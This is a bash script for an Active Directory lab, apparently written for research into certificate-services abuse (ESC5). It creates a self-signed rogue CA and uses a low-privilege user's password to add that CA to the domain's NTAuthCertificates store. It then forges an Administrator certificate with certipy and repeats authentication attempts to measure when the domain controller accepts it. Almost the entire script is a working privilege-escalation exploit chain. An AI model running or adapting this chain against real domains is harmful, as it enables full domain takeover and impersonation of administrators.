#!/usr/bin/env bash
# esc5a-ntauth.sh - ESC5 sub-case A: bob writes a rogue CA into
# CN=NTAuthCertificates, then forges an Administrator certificate.
#
# Also answers open question 3 (propagation and caching: what was needed, and
# what KDC_ERR_CLIENT_NOT_TRUSTED looks like before) with timestamps.
set -u
export PATH=$HOME/.local/bin:$PATH
W=/tmp/esc5a
mkdir -p "$W"; cd "$W" || exit 1

DC=10.0.0.10
CA=10.0.0.11
NTAUTH="CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local"
LDAP="ldap://$DC:389"
SID_ADMIN='S-1-5-21-1111111111-2222222222-3333333333-500'
TEMPLATE_PFX=/tmp/esc4/minimal-admin.pfx

ts() { date '+%H:%M:%S'; }
say() { printf '\n[%s] ==== %s ====\n' "$(ts)" "$*"; }

say "0. inputs"
ls -la "$TEMPLATE_PFX" 2>&1 || echo "MISSING template pfx, will drop -template"

say "1. build the rogue CA (openssl, self-signed, 10 years)"
openssl req -x509 -newkey rsa:2048 -nodes -days 3650 \
  -keyout rogue.key -out rogue.crt -subj "/CN=ESC-Rogue-CA/O=lab.local" 2>&1 | tail -2
openssl pkcs12 -export -out rogue.pfx -inkey rogue.key -in rogue.crt -passout pass: 2>&1
openssl x509 -in rogue.crt -outform DER -out rogue.der
openssl x509 -in rogue.crt -noout -subject -issuer -dates -fingerprint -sha256

say "2. read NTAuth as bob before the write"
ldapsearch -H "$LDAP" -D "bob@lab.local" -w 'P@ssw0rd-bob' -x \
  -b "$NTAUTH" cACertificate 2>&1 | grep -E '^dn:|^cACertificate::' | cut -c1-80

say "3. bob adds the rogue CA to NTAuthCertificates (ldapmodify)"
B64=$(base64 -w0 rogue.der)
printf 'dn: %s\nchangetype: modify\nadd: cACertificate\ncACertificate:: %s\n' "$NTAUTH" "$B64" > ntauth.ldif
T0=$(date +%s)
ldapmodify -H "$LDAP" -D "bob@lab.local" -w 'P@ssw0rd-bob' -x -f ntauth.ldif 2>&1
echo "T0 add end: $(ts)"

say "4. read back the count"
ldapsearch -H "$LDAP" -D "bob@lab.local" -w 'P@ssw0rd-bob' -x \
  -b "$NTAUTH" cACertificate 2>&1 | grep -cE '^cACertificate::'

say "5. forge an Administrator certificate with the rogue CA"
FORGE_ARGS=(-ca-pfx rogue.pfx -upn 'administrator@lab.local' -sid "$SID_ADMIN" -crl 'ldap:///' -out administrator_forged.pfx)
if [ -f "$TEMPLATE_PFX" ]; then FORGE_ARGS+=(-template "$TEMPLATE_PFX"); fi
certipy forge "${FORGE_ARGS[@]}" 2>&1
openssl pkcs12 -in administrator_forged.pfx -nopass -clcerts -nokeys -out forged.crt 2>/dev/null
openssl x509 -in forged.crt -noout -subject -issuer -dates -ext extendedKeyUsage 2>&1

say "6. authenticate and measure how long the DC takes to trust the new CA"
ATTEMPT=0; GOT=0
while [ $ATTEMPT -lt 20 ]; do
    ATTEMPT=$((ATTEMPT+1))
    OUT=$(certipy auth -pfx administrator_forged.pfx -dc-ip $DC -ns $DC 2>&1)
    ELAPSED=$(( $(date +%s) - T0 ))
    echo "--- attempt $ATTEMPT at $(ts) (T0+${ELAPSED}s) ---"
    printf '%s\n' "$OUT" | grep -E 'Got TGT|Got hash|KDC_ERR|error|Error|STATUS|\[-\]|\[+\]' | head -8
    if printf '%s' "$OUT" | grep -q 'Got TGT'; then
        GOT=1
        echo "PROPAGATION_RESULT: TGT after ${ELAPSED}s with no restart and no replication command"
        break
    fi
    sleep 20
done
if [ $GOT -eq 0 ]; then
    echo "PROPAGATION_RESULT: still not trusted after $(( $(date +%s) - T0 ))s"
    echo "--- full output of the last attempt ---"
    certipy auth -pfx administrator_forged.pfx -dc-ip $DC -ns $DC 2>&1 | tail -15
fi

say "done"
